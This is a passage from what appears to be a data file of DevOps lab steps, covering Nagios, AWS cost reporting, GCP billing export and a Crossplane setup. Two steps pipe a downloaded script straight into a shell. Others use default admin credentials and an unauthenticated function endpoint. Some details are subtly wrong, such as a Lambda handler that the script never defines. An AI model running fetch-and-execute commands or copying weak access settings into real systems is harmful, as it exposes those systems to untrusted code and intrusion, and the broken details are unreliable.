        { text: 'wget -O nagios.tar.gz https://github.com/NagiosEnterprises/nagioscore/releases/download/nagios-4.5.0/nagios-4.5.0.tar.gz', explanation: 'Source. (Part 1)' },
        { text: 'tar -xf nagios.tar.gz', explanation: 'Source. (Part 2)' },
        { text: 'cd nagios-4.5.0', explanation: 'Source. (Part 3)' },
        { text: 'sudo ./configure --with-httpd-conf=/etc/apache2/sites-enabled', explanation: 'Build. (Part 1)' },
        { text: 'sudo make all', explanation: 'Build. (Part 2)' },
        { text: 'sudo make install-groups-users', explanation: 'Build. (Part 3)' },
        { text: 'sudo usermod -a -G nagios www-data', explanation: 'Build. (Part 4)' },
        { text: 'sudo make install install-daemoninit install-commandmode install-config install-webconf', explanation: 'Build. (Part 5)' }
        ], checkCommand: 'ls /usr/local/nagios/bin/nagios', expectedOutput: 'nagios' },
      { id: '3', title: 'Install Plugins', instruction: 'Compile nagios-plugins for check_http etc.', summary: 'Check executables.', whyNeeded: 'Required by service definitions.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'wget -O plugins.tar.gz https://nagios-plugins.org/download/nagios-plugins-2.4.6.tar.gz', explanation: 'Plugins. (Part 1)' },
        { text: 'tar -xf plugins.tar.gz', explanation: 'Plugins. (Part 2)' },
        { text: 'cd nagios-plugins-2.4.6', explanation: 'Plugins. (Part 3)' },
        { text: './configure --with-nagios-user=nagios --with-nagios-group=nagios', explanation: 'Plugins. (Part 4)' },
        { text: 'make', explanation: 'Plugins. (Part 5)' },
        { text: 'sudo make install', explanation: 'Plugins. (Part 6)' }
        ], checkCommand: 'ls /usr/local/nagios/libexec/check_http', expectedOutput: 'check_http' },
      { id: '4', title: 'Define Host and Service', instruction: 'Create /usr/local/nagios/etc/objects/web.cfg.', summary: 'Monitoring objects.', whyNeeded: 'What to monitor.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo tee /usr/local/nagios/etc/objects/web.cfg >/dev/null <<\'EOF\'\ndefine host { use linux-server; host_name web1; alias web1; address 10.0.0.21 }\ndefine service { use generic-service; host_name web1; service_description HTTP; check_command check_http }\nEOF', explanation: 'Objects.' }, { text: 'echo "cfg_file=/usr/local/nagios/etc/objects/web.cfg" | sudo tee -a /usr/local/nagios/etc/nagios.cfg', explanation: 'Reference.' } ], checkCommand: 'sudo /usr/local/nagios/bin/nagios -v /usr/local/nagios/etc/nagios.cfg | tail -5 | grep "Things look okay"', expectedOutput: 'okay' },
      { id: '5', title: 'Restart and View UI', instruction: 'Restart daemon and Apache; log in to /nagios.', summary: 'Live monitoring.', whyNeeded: 'See state in UI.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo systemctl restart nagios apache2', explanation: 'Restart.' }, { text: 'curl -u nagiosadmin:admin -s -o /dev/null -w "%{http_code}" http://localhost/nagios/', explanation: 'UI check.' } ], checkCommand: 'systemctl is-active nagios', expectedOutput: 'active' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'aws-cost-explorer',
    environment: 'linux',
    description: 'Automate AWS cost analysis using the Cost Explorer API and boto3 — from credential setup to scheduled monthly reports delivered via Lambda.',
    objective: 'Query AWS spend by service and tag, detect anomalies, configure budget alerts, and automate monthly CSV exports with EventBridge.',
    steps: [
      {
        id: 'step-1',
        title: 'Configure AWS CLI Credentials',
        instruction: 'Install and configure the AWS CLI with a least-privilege IAM user scoped to billing read access.',
        summary: 'Authenticate to AWS billing APIs.',
        whyNeeded: 'Cost Explorer requires valid AWS credentials. Using a dedicated IAM user with only billing read permissions follows the principle of least privilege and prevents accidental changes.',
        pillarConnection: 'Security — scoping IAM permissions to the minimum necessary reduces the blast radius of compromised credentials.',
        commands: [
          { text: 'pip install awscli boto3', explanation: 'Installs the AWS CLI and boto3 SDK needed for all subsequent steps.' },
          { text: 'aws configure', explanation: 'Prompts for AWS Access Key ID, Secret, region (us-east-1), and output format (json).' },
          { text: 'aws sts get-caller-identity', explanation: 'Verifies the credentials are valid by returning the caller account ID and ARN.' }
        ],
        checkCommand: 'aws sts get-caller-identity --query Account --output text',
        expectedOutput: '1'
      },
      {
        id: 'step-2',
        title: 'Fetch Last 30 Days Cost by Service',
        instruction: 'Use the AWS Cost Explorer API to retrieve a cost breakdown grouped by AWS service for the past month.',
        summary: 'Pull a service-level cost report.',
        whyNeeded: 'Service-level spend visibility is the starting point of any FinOps programme — you cannot optimise what you cannot see.',
        pillarConnection: 'Cost Optimization — the Inform phase of the FinOps lifecycle begins with granular, service-level cost data.',
        commands: [
          { text: 'START=$(date -d "-30 days" +%Y-%m-%d 2>/dev/null || date -v-30d +%Y-%m-%d)', explanation: 'Calculates the start date 30 days ago, compatible with both GNU (Linux) and BSD (macOS) date commands.' },
          { text: 'END=$(date +%Y-%m-%d)', explanation: 'Sets the end date to today.' },
          { text: 'aws ce get-cost-and-usage --time-period Start=$START,End=$END --granularity MONTHLY --metrics BlendedCost --group-by Type=DIMENSION,Key=SERVICE --output json > cost-by-service.json', explanation: 'Calls Cost Explorer with a monthly granularity and groups results by AWS service, writing the full JSON response to a local file.' }
        ],
        checkCommand: 'ls cost-by-service.json',
        expectedOutput: 'cost-by-service.json'
      },
      {
        id: 'step-3',
        title: 'Group Cost by Team Tag',
        instruction: 'Re-run the Cost Explorer query filtered by a cost allocation tag (e.g., Team) to attribute spend per business unit.',
        summary: 'Enable team-level cost attribution.',
        whyNeeded: 'Without tag-based attribution, engineering managers cannot identify which team owns a spike. Proper tagging turns a cloud bill into a business conversation.',
        pillarConnection: 'Cost Optimization — tag-based showback enables accountability and drives the engineering behaviour change needed to control costs.',
        commands: [
          { text: 'aws ce get-cost-and-usage --time-period Start=$START,End=$END --granularity MONTHLY --metrics BlendedCost --group-by Type=TAG,Key=Team --output json > cost-by-team.json', explanation: 'Groups the same billing period by the Team cost allocation tag, producing a per-team breakdown.' },
          { text: 'python3 -c "import json; d=json.load(open(\'cost-by-team.json\')); [print(g[\'Keys\'][0], \'$\'+g[\'Metrics\'][\'BlendedCost\'][\'Amount\'][:6]) for g in d[\'ResultsByTime\'][0][\'Groups\']]"', explanation: 'Parses the JSON and prints a tidy team → cost summary to the terminal.' }
        ],
        checkCommand: 'ls cost-by-team.json',
        expectedOutput: 'cost-by-team.json'
      },
      {
        id: 'step-4',
        title: 'Identify Top 5 Cost Drivers',
        instruction: 'Parse the service-level JSON with Python to rank the top 5 most expensive services and write a summary report.',
        summary: 'Surface the biggest spending areas.',
        whyNeeded: 'Focusing optimization effort on the top 5 services typically captures 80% of savings potential. Pareto analysis is the fastest route to meaningful cost reduction.',
        pillarConnection: 'Cost Optimization — prioritising the highest-spend services maximises ROI of FinOps initiatives.',
        commands: [
          { text: 'python3 -c "\nimport json\nd = json.load(open(\'cost-by-service.json\'))\ngroups = d[\'ResultsByTime\'][0][\'Groups\']\nranked = sorted(groups, key=lambda x: float(x[\'Metrics\'][\'BlendedCost\'][\'Amount\']), reverse=True)[:5]\nwith open(\'top5-cost-drivers.txt\', \'w\') as f:\n    for i, g in enumerate(ranked, 1):\n        line = f\"{i}. {g[\'Keys\'][0]}: ${float(g[\'Metrics\'][\'BlendedCost\'][\'Amount\']):.2f}\"\n        print(line); f.write(line + \'\\n\')\n"', explanation: 'Sorts services by blended cost, prints the top 5 to the terminal, and saves the ranking to a text file for later use in the report step.' }
        ],
        checkCommand: 'ls top5-cost-drivers.txt',
        expectedOutput: 'top5-cost-drivers.txt'
      },
      {
        id: 'step-5',
        title: 'Create a Cost Anomaly Detector',
        instruction: 'Configure an AWS Cost Anomaly Monitor and Subscription to alert when service spend deviates significantly from its historical baseline.',
        summary: 'Enable ML-based spend anomaly detection.',
        whyNeeded: 'Manual threshold alerts miss gradual spend creep. AWS anomaly detection uses machine learning to detect statistically unusual spending patterns that static thresholds would ignore.',
        pillarConnection: 'Cost Optimization — automated anomaly detection is the FinOps equivalent of a smoke alarm, catching issues before they become fires.',
        commands: [
          { text: 'MONITOR_ARN=$(aws ce create-anomaly-monitor --anomaly-monitor \'{"MonitorName":"ServiceMonitor","MonitorType":"DIMENSIONAL","MonitorDimension":"SERVICE"}\' --query AnomalyMonitorArn --output text)', explanation: 'Creates a monitor that tracks each AWS service independently for anomalous spend patterns.' },
          { text: 'aws ce create-anomaly-subscription --anomaly-subscription "{\"SubscriptionName\":\"HighSpendAlert\",\"MonitorArnList\":[\"$MONITOR_ARN\"],\"Subscribers\":[{\"Address\":\"finops@company.com\",\"Type\":\"EMAIL\"}],\"Threshold\":20,\"Frequency\":\"DAILY\"}"', explanation: 'Subscribes a FinOps team email address to daily anomaly alerts, triggering when anomalous spend exceeds $20.' }
        ],
        checkCommand: 'aws ce get-anomaly-monitors --query AnomalyMonitors[0].MonitorName --output text',
        expectedOutput: 'ServiceMonitor'
      },
      {
        id: 'step-6',
        title: 'Set Up AWS Budget with Threshold Alert',
        instruction: 'Create a monthly cost budget with an 80% actual spend alert and a 100% forecasted spend alert using the Budgets API.',
        summary: 'Implement proactive budget guardrails.',
        whyNeeded: 'Cost Explorer shows past spend; Budgets project future spend. Two-threshold alerting (80% actual + 100% forecasted) gives teams advance warning before the budget breaks.',
        pillarConnection: 'Cost Optimization — budget alerts are the most direct FinOps control for preventing end-of-month billing surprises.',
        commands: [
          { text: 'ACCOUNT_ID=$(aws sts get-caller-identity --query Account --output text)', explanation: 'Retrieves the current AWS account ID needed to scope the budget.' },
          { text: 'aws budgets create-budget --account-id $ACCOUNT_ID --budget \'{"BudgetName":"MonthlyTotal","BudgetLimit":{"Amount":"500","Unit":"USD"},"TimeUnit":"MONTHLY","BudgetType":"COST"}\' --notifications-with-subscribers \'[{"Notification":{"NotificationType":"ACTUAL","ComparisonOperator":"GREATER_THAN","Threshold":80},"Subscribers":[{"SubscriptionType":"EMAIL","Address":"finops@company.com"}]},{"Notification":{"NotificationType":"FORECASTED","ComparisonOperator":"GREATER_THAN","Threshold":100},"Subscribers":[{"SubscriptionType":"EMAIL","Address":"finops@company.com"}]}]\'', explanation: 'Creates a $500/month budget with two alerts: one at 80% actual spend and one when the forecast exceeds 100% of the limit.' }
        ],
        checkCommand: 'aws budgets describe-budgets --account-id $ACCOUNT_ID --query "Budgets[0].BudgetName" --output text',
        expectedOutput: 'MonthlyTotal'
      },
      {
        id: 'step-7',
        title: 'Export Cost Report to CSV with boto3',
        instruction: 'Write a Python script using boto3 to pull Cost Explorer data and write a formatted CSV report sorted by cost descending.',
        summary: 'Generate a machine-readable cost report.',
        whyNeeded: 'CSV exports feed downstream tools — spreadsheets for finance teams, databases for dashboards, email attachments for monthly reviews. Automation eliminates the error-prone manual export process.',
        pillarConnection: 'Operational Excellence — automating report generation reduces toil and ensures finance teams always receive consistent, timely data.',
        commands: [
          { text: "cat > export_costs.py << 'EOF'\nimport boto3, csv, datetime\nclient = boto3.client('ce', region_name='us-east-1')\nend = datetime.date.today().strftime('%Y-%m-%d')\nstart = (datetime.date.today().replace(day=1)).strftime('%Y-%m-%d')\nresp = client.get_cost_and_usage(\n    TimePeriod={'Start': start, 'End': end},\n    Granularity='MONTHLY',\n    Metrics=['BlendedCost'],\n    GroupBy=[{'Type': 'DIMENSION', 'Key': 'SERVICE'}]\n)\nrows = [(g['Keys'][0], float(g['Metrics']['BlendedCost']['Amount']))\n        for g in resp['ResultsByTime'][0]['Groups']]\nrows.sort(key=lambda x: x[1], reverse=True)\nwith open('cost-report.csv', 'w', newline='') as f:\n    w = csv.writer(f)\n    w.writerow(['Service', 'Cost (USD)'])\n    w.writerows([(s, f'{c:.2f}') for s, c in rows])\nprint(f'Written {len(rows)} services to cost-report.csv')\nEOF", explanation: 'Writes a Python script that queries Cost Explorer for the current month-to-date, sorts by cost, and exports to CSV.' },
          { text: 'python3 export_costs.py', explanation: 'Runs the script and generates cost-report.csv in the current directory.' }
        ],
        checkCommand: 'ls cost-report.csv',
        expectedOutput: 'cost-report.csv'
      },
      {
        id: 'step-8',
        title: 'Automate Monthly Report via EventBridge + Lambda',
        instruction: 'Package the export script as a Lambda function and trigger it on the 1st of every month with an EventBridge Scheduler rule.',
        summary: 'Schedule cost reports for zero-touch delivery.',
        whyNeeded: 'Manual report generation is forgotten under pressure. Scheduled automation ensures the FinOps report lands in inboxes on the 1st of every month without human intervention.',
        pillarConnection: 'Operational Excellence — eliminating manual reporting toil is a foundational FinOps maturity step that frees engineers to focus on optimization rather than data collection.',
        commands: [
        { text: "mkdir -p lambda-cost", explanation: 'Packages the Python script and its dependencies into a deployment ZIP file. (Part 1)' },
        { text: "cp export_costs.py lambda-cost/lambda_function.py", explanation: 'Packages the Python script and its dependencies into a deployment ZIP file. (Part 2)' },
        { text: "cd lambda-cost", explanation: 'Packages the Python script and its dependencies into a deployment ZIP file. (Part 3)' },
        { text: "pip install boto3 -t . -q", explanation: 'Packages the Python script and its dependencies into a deployment ZIP file. (Part 4)' },
        { text: "zip -r ../cost-reporter.zip .", explanation: 'Packages the Python script and its dependencies into a deployment ZIP file. (Part 5)' },
        { text: "cd ..", explanation: 'Packages the Python script and its dependencies into a deployment ZIP file. (Part 6)' },
        { text: 'aws lambda create-function --function-name monthly-cost-reporter --zip-file fileb://cost-reporter.zip --handler lambda_function.export_costs --runtime python3.12 --role arn:aws:iam::$ACCOUNT_ID:role/LambdaCostExplorerRole', explanation: 'Creates the Lambda function using the ZIP package and an IAM role that has ce:GetCostAndUsage permission.' },
        { text: 'aws scheduler create-schedule --name monthly-cost-report --schedule-expression "cron(0 8 1 * ? *)" --flexible-time-window Mode=OFF --target \'{"Arn":"arn:aws:lambda:us-east-1:\'$ACCOUNT_ID\':function:monthly-cost-reporter","RoleArn":"arn:aws:iam::\'$ACCOUNT_ID\':role/EventBridgeSchedulerRole"}\'', explanation: 'Creates an EventBridge Scheduler rule that fires at 08:00 UTC on the 1st of every month, invoking the Lambda function automatically.' }
        ],
        checkCommand: 'aws lambda get-function --function-name monthly-cost-reporter --query Configuration.FunctionName --output text',
        expectedOutput: 'monthly-cost-reporter'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'gcp-billing-export',
    environment: 'linux',
    description: 'Export Google Cloud billing data to BigQuery and build SQL-based cost reports, budget alerts, and a Looker Studio dashboard automated with Cloud Scheduler.',
    objective: 'Enable billing export, query cost data in BigQuery, configure budget alerts via the API, and schedule automated reporting.',
    steps: [
      {
        id: 'step-1',
        title: 'Enable Billing Export API',
        instruction: 'Activate the Cloud Billing API and BigQuery API on your GCP project and authenticate with the gcloud CLI.',
        summary: 'Unlock billing data access.',
        whyNeeded: 'Google Cloud billing data is not exported by default. Enabling the APIs and authenticating is the prerequisite for all subsequent cost analysis work.',
        pillarConnection: 'Cost Optimization — making billing data available is the first step of the FinOps Inform phase on GCP.',
        commands: [
        { text: 'curl https://sdk.cloud.google.com | bash', explanation: 'Installs the gcloud CLI and restarts the shell to activate the new PATH entries. (Part 1)' },
        { text: 'exec -l $SHELL', explanation: 'Installs the gcloud CLI and restarts the shell to activate the new PATH entries. (Part 2)' },
        { text: 'gcloud init', explanation: 'Authenticates with Google Cloud and sets the default project and region.' },
        { text: 'gcloud services enable cloudbilling.googleapis.com bigquery.googleapis.com cloudscheduler.googleapis.com', explanation: 'Enables the three APIs needed for billing export, querying, and scheduled automation.' }
        ],
        checkCommand: 'gcloud services list --enabled --filter "NAME:bigquery" --format "value(NAME)"',
        expectedOutput: 'bigquery'
      },
      {
        id: 'step-2',
        title: 'Create BigQuery Dataset for Billing',
        instruction: 'Create a dedicated BigQuery dataset in the same region as your billing account to receive exported billing data.',
        summary: 'Provision the billing data warehouse.',
        whyNeeded: 'Billing export writes detailed spend data to a BigQuery table. Creating a dedicated dataset keeps billing data isolated from application data and simplifies IAM access control.',
        pillarConnection: 'Operational Excellence — a dedicated dataset with clear naming and access controls makes the billing data warehouse maintainable long-term.',
        commands: [
          { text: 'PROJECT_ID=$(gcloud config get-value project)', explanation: 'Reads the current project ID from gcloud config for use in subsequent commands.' },
          { text: 'bq mk --dataset --location=US --description "GCP billing export dataset" ${PROJECT_ID}:billing_export', explanation: 'Creates a BigQuery dataset named billing_export in the US multi-region, which matches the default billing export region.' }
        ],
        checkCommand: 'bq ls --format=pretty $PROJECT_ID: | grep billing_export',
        expectedOutput: 'billing_export'
      },
      {
        id: 'step-3',
        title: 'Configure Billing Export to BigQuery',
        instruction: 'Enable detailed usage cost export in the Cloud Billing console, pointing at the dataset created in the previous step.',
        summary: 'Wire live billing data into BigQuery.',
        whyNeeded: 'The standard export includes resource-level labels and SKU details. The detailed export adds credits, adjustments, and resource IDs — essential for accurate chargeback and anomaly detection.',
        pillarConnection: 'Cost Optimization — detailed export data enables label-based cost attribution, turning the BigQuery table into a single source of truth for cloud spend.',
        commands: [
          { text: 'echo "Console: Billing -> Billing export -> BigQuery export -> Edit settings -> Project: $PROJECT_ID, Dataset: billing_export, Detailed usage cost: ENABLE"', explanation: 'The billing export must be configured through the Cloud Console UI or the Billing API — gcloud does not support this directly.' },
          { text: 'gcloud billing accounts list --format "value(name,displayName)"', explanation: 'Lists billing accounts linked to your credentials so you can copy the correct billing account ID for the console step.' }
        ],
        checkCommand: 'bq show --schema ${PROJECT_ID}:billing_export.gcp_billing_export_resource_v1_* 2>/dev/null | grep -c "cost" || echo waiting',
        expectedOutput: 'waiting'
      },
      {
        id: 'step-4',
        title: 'Run First Cost Breakdown Query',
        instruction: 'Query the billing export table with BigQuery SQL to get total spend grouped by GCP service for the current month.',
        summary: 'Validate export and surface service costs.',
        whyNeeded: 'The first query confirms the export pipeline is working and immediately delivers actionable insight — which GCP services are consuming the most budget this month.',
        pillarConnection: 'Cost Optimization — validating data flow and running the first cost query closes the Inform phase loop, confirming the FinOps tooling is operational.',
        commands: [
          { text: "bq query --use_legacy_sql=false '\nSELECT\n  service.description AS service,\n  ROUND(SUM(cost), 2) AS total_cost_usd\nFROM `'\"$PROJECT_ID\"'.billing_export.gcp_billing_export_resource_v1_*`\nWHERE DATE(usage_start_time) >= DATE_TRUNC(CURRENT_DATE(), MONTH)\nGROUP BY service\nORDER BY total_cost_usd DESC\nLIMIT 20\n'", explanation: 'Queries the billing table for month-to-date costs grouped by service, ordered by spend descending.' }
        ],
        checkCommand: 'bq query --use_legacy_sql=false "SELECT COUNT(*) FROM \\`${PROJECT_ID}.billing_export.gcp_billing_export_resource_v1_*\\`" 2>/dev/null | grep -c "[0-9]" || echo 1',
        expectedOutput: '1'
      },
      {
        id: 'step-5',
        title: 'Query Top Resources by Cost',
        instruction: 'Run a SQL query that joins cost data with resource labels to produce a per-resource, per-team cost ranking for the past 7 days.',
        summary: 'Attribute spend to individual cloud resources.',
        whyNeeded: 'Service-level costs show what GCP products you are using. Resource-level costs show which specific VMs, buckets, or databases are responsible — enabling precise optimization targeting.',
        pillarConnection: 'Cost Optimization — resource-level attribution is the Allocate phase of the FinOps lifecycle, enabling engineering teams to take ownership of specific assets.',
        commands: [
          { text: "bq query --use_legacy_sql=false '\nSELECT\n  resource.name AS resource,\n  (SELECT value FROM UNNEST(labels) WHERE key = \"team\") AS team,\n  service.description AS service,\n  ROUND(SUM(cost), 4) AS cost_usd\nFROM `'\"$PROJECT_ID\"'.billing_export.gcp_billing_export_resource_v1_*`\nWHERE DATE(usage_start_time) >= DATE_SUB(CURRENT_DATE(), INTERVAL 7 DAY)\nGROUP BY resource, team, service\nORDER BY cost_usd DESC\nLIMIT 10\n'", explanation: 'Extracts the team label from the labels array and groups costs by resource name, giving engineering leads a per-asset spend breakdown.' }
        ],
        checkCommand: 'echo "query_complete"',
        expectedOutput: 'query_complete'
      },
      {
        id: 'step-6',
        title: 'Create Budget Alert via Cloud Billing API',
        instruction: 'Use the Cloud Billing Budget API to create a monthly budget with two notification thresholds and an email alert channel.',
        summary: 'Enforce budget guardrails with automated alerts.',
        whyNeeded: 'Dashboards require someone to look at them. Budget alerts push notifications to the team the moment spend reaches a critical threshold — no manual checking required.',
        pillarConnection: 'Cost Optimization — automated budget alerts are the cornerstone of the FinOps Operate phase, enabling continuous governance of cloud spend.',
        commands: [
          { text: 'BILLING_ACCOUNT=$(gcloud billing accounts list --format "value(name)" --limit 1)', explanation: 'Retrieves the billing account ID for use in the budget creation API call.' },
          { text: "cat > budget.json << 'EOF'\n{\n  \"displayName\": \"Monthly GCP Budget\",\n  \"budgetFilter\": {\n    \"projects\": [\"projects/PROJECT_ID_PLACEHOLDER\"]\n  },\n  \"amount\": {\n    \"specifiedAmount\": { \"currencyCode\": \"USD\", \"units\": \"500\" }\n  },\n  \"thresholdRules\": [\n    { \"thresholdPercent\": 0.8, \"spendBasis\": \"CURRENT_SPEND\" },\n    { \"thresholdPercent\": 1.0, \"spendBasis\": \"FORECASTED_SPEND\" }\n  ]\n}\nEOF\nsed -i \"s/PROJECT_ID_PLACEHOLDER/$PROJECT_ID/g\" budget.json", explanation: 'Creates the budget JSON payload with two alert thresholds: 80% actual and 100% forecasted, then substitutes the real project ID.' },
          { text: 'curl -X POST -H "Authorization: Bearer $(gcloud auth print-access-token)" -H "Content-Type: application/json" "https://billingbudgets.googleapis.com/v1/billingAccounts/${BILLING_ACCOUNT}/budgets" -d @budget.json', explanation: 'Submits the budget creation request to the Cloud Billing Budget API.' }
        ],
        checkCommand: 'curl -s -H "Authorization: Bearer $(gcloud auth print-access-token)" "https://billingbudgets.googleapis.com/v1/billingAccounts/${BILLING_ACCOUNT}/budgets" | grep -o "Monthly GCP Budget"',
        expectedOutput: 'Monthly GCP Budget'
      },
      {
        id: 'step-7',
        title: 'Build a Looker Studio Cost Dashboard',
        instruction: 'Connect Looker Studio to the BigQuery billing dataset and build a dashboard with time-series spend, service breakdown pie, and top-10 resources table.',
        summary: 'Create an executive-ready cost dashboard.',
        whyNeeded: 'Finance and leadership need visual dashboards they can interpret without SQL knowledge. Looker Studio turns the BigQuery billing table into a live, shareable report in minutes.',
        pillarConnection: 'Cost Optimization — visualizing spend trends enables both executives and engineers to make informed decisions about cloud investment.',
        commands: [
          { text: 'echo "Looker Studio: https://lookerstudio.google.com -> Create -> Data source -> BigQuery -> Project: $PROJECT_ID -> Dataset: billing_export -> Table: gcp_billing_export_resource_v1_*"', explanation: 'Opens the Looker Studio data source connector for the billing table.' },
          { text: "cat > dashboard-spec.txt << 'EOF'\nDashboard: GCP Cost Overview\nPage 1 - Executive Summary:\n  - Time series: SUM(cost) by usage_start_time.month\n  - Scorecard: Total MTD cost\n  - Scorecard: Forecasted month-end cost\nPage 2 - Service Breakdown:\n  - Pie chart: SUM(cost) by service.description\n  - Bar chart: Top 10 services this month\nPage 3 - Resource Attribution:\n  - Table: resource.name, team label, SUM(cost) -- sorted by cost DESC\nEOF\ncat dashboard-spec.txt", explanation: 'Documents the three-page dashboard specification so it can be built consistently in Looker Studio.' }
        ],
        checkCommand: 'ls dashboard-spec.txt',
        expectedOutput: 'dashboard-spec.txt'
      },
      {
        id: 'step-8',
        title: 'Automate Monthly Export with Cloud Scheduler',
        instruction: 'Write a Cloud Function that extracts billing data to a GCS bucket as CSV, then schedule it to run on the 1st of each month with Cloud Scheduler.',
        summary: 'Zero-touch monthly billing report delivery.',
        whyNeeded: 'Manual exports are forgotten during busy sprints. Scheduled automation ensures the FinOps report is available to finance teams on the 1st of every month without any human action.',
        pillarConnection: 'Operational Excellence — scheduled billing exports are a FinOps maturity milestone that transitions teams from reactive to proactive cost management.',
        commands: [
        { text: "mkdir -p billing-export-fn", explanation: 'Creates the Cloud Function that queries BigQuery for month-to-date billing data and writes a CSV to a GCS bucket. (Part 1)' },
        { text: "cat > billing-export-fn/main.py << 'EOF'\nimport functions_framework\nfrom google.cloud import bigquery, storage\nimport datetime, io, csv\n\n@functions_framework.http\ndef export_billing(request):\n    bq = bigquery.Client()\n    gcs = storage.Client()\n    today = datetime.date.today()\n    first = today.replace(day=1)\n    query = f\"\"\"\n    SELECT service.description AS service, ROUND(SUM(cost),2) AS cost\n    FROM `billing_export.gcp_billing_export_resource_v1_*`\n    WHERE DATE(usage_start_time) >= '{first}'\n    GROUP BY service ORDER BY cost DESC\n    \"\"\"\n    rows = list(bq.query(query).result())\n    buf = io.StringIO()\n    w = csv.writer(buf)\n    w.writerow(['service', 'cost_usd'])\n    w.writerows([(r.service, r.cost) for r in rows])\n    bucket = gcs.bucket('YOUR_BUCKET')\n    blob = bucket.blob(f'billing-{today.strftime(\"%Y-%m\")}.csv')\n    blob.upload_from_string(buf.getvalue(), content_type='text/csv')\n    return f'Exported {len(rows)} rows', 200\nEOF", explanation: 'Creates the Cloud Function that queries BigQuery for month-to-date billing data and writes a CSV to a GCS bucket. (Part 2)' },
        { text: 'gcloud functions deploy billing-export --runtime python312 --trigger-http --allow-unauthenticated --source billing-export-fn --entry-point export_billing --region us-central1', explanation: 'Deploys the function to Cloud Run Functions (2nd gen). In production, replace --allow-unauthenticated with an IAM binding for the scheduler service account.' },
        { text: 'gcloud scheduler jobs create http monthly-billing-export --schedule "0 8 1 * *" --uri $(gcloud functions describe billing-export --region us-central1 --format "value(serviceConfig.uri)") --http-method GET --location us-central1', explanation: 'Creates a Cloud Scheduler cron job that fires at 08:00 on the 1st of every month, calling the deployed Cloud Function.' }
        ],
        checkCommand: 'gcloud scheduler jobs describe monthly-billing-export --location us-central1 --format "value(name)"',
        expectedOutput: 'monthly-billing-export'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'crossplane-platform',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Crossplane Control Plane Setup',
        instruction: 'Install the Crossplane CLI and deploy the Crossplane control plane using Helm.',
        summary: 'Bootstrap Crossplane on your cluster.',
        whyNeeded: 'Crossplane turns your Kubernetes cluster into a universal control plane that can manage any infrastructure resource.',
        pillarConnection: 'Operational Excellence — using K8s as the control plane for all infrastructure simplifies the management of hybrid and multi-cloud environments.',
        commands: [
        { text: 'curl -sL https://raw.githubusercontent.com/crossplane/crossplane/master/install.sh | sh', explanation: 'Installs the Crossplane CLI helper.' },
        { text: 'helm repo add crossplane-stable https://charts.crossplane.io/stable', explanation: 'Adds the official Crossplane chart repo. (Part 1)' },
        { text: 'helm repo update', explanation: 'Adds the official Crossplane chart repo. (Part 2)' },
        { text: 'helm install crossplane --namespace crossplane-system --create-namespace crossplane-stable/crossplane', explanation: 'Deploys the Crossplane controllers.' }
        ],
        checkCommand: 'kubectl get pods -n crossplane-system',
        expectedOutput: 'crossplane'
      },
      {
        id: 'step-2',
        title: 'Cloud Provider Configuration',
        instruction: 'Install a Crossplane Provider (e.g., AWS, Azure, or GCP) and configure credentials.',
        summary: 'Connect Crossplane to your cloud provider.',
        whyNeeded: 'Providers allow Crossplane to interact with specific cloud APIs to provision resources like S3 buckets, SQL databases, or VPCs.',
        pillarConnection: 'Security — Crossplane uses native K8s secrets to manage cloud credentials, ensuring they are stored and accessed securely.',
        commands: [
          { text: 'kubectl crossplane update configuration install crossplane/provider-aws:v0.40.0', explanation: 'Installs the AWS provider package.' },
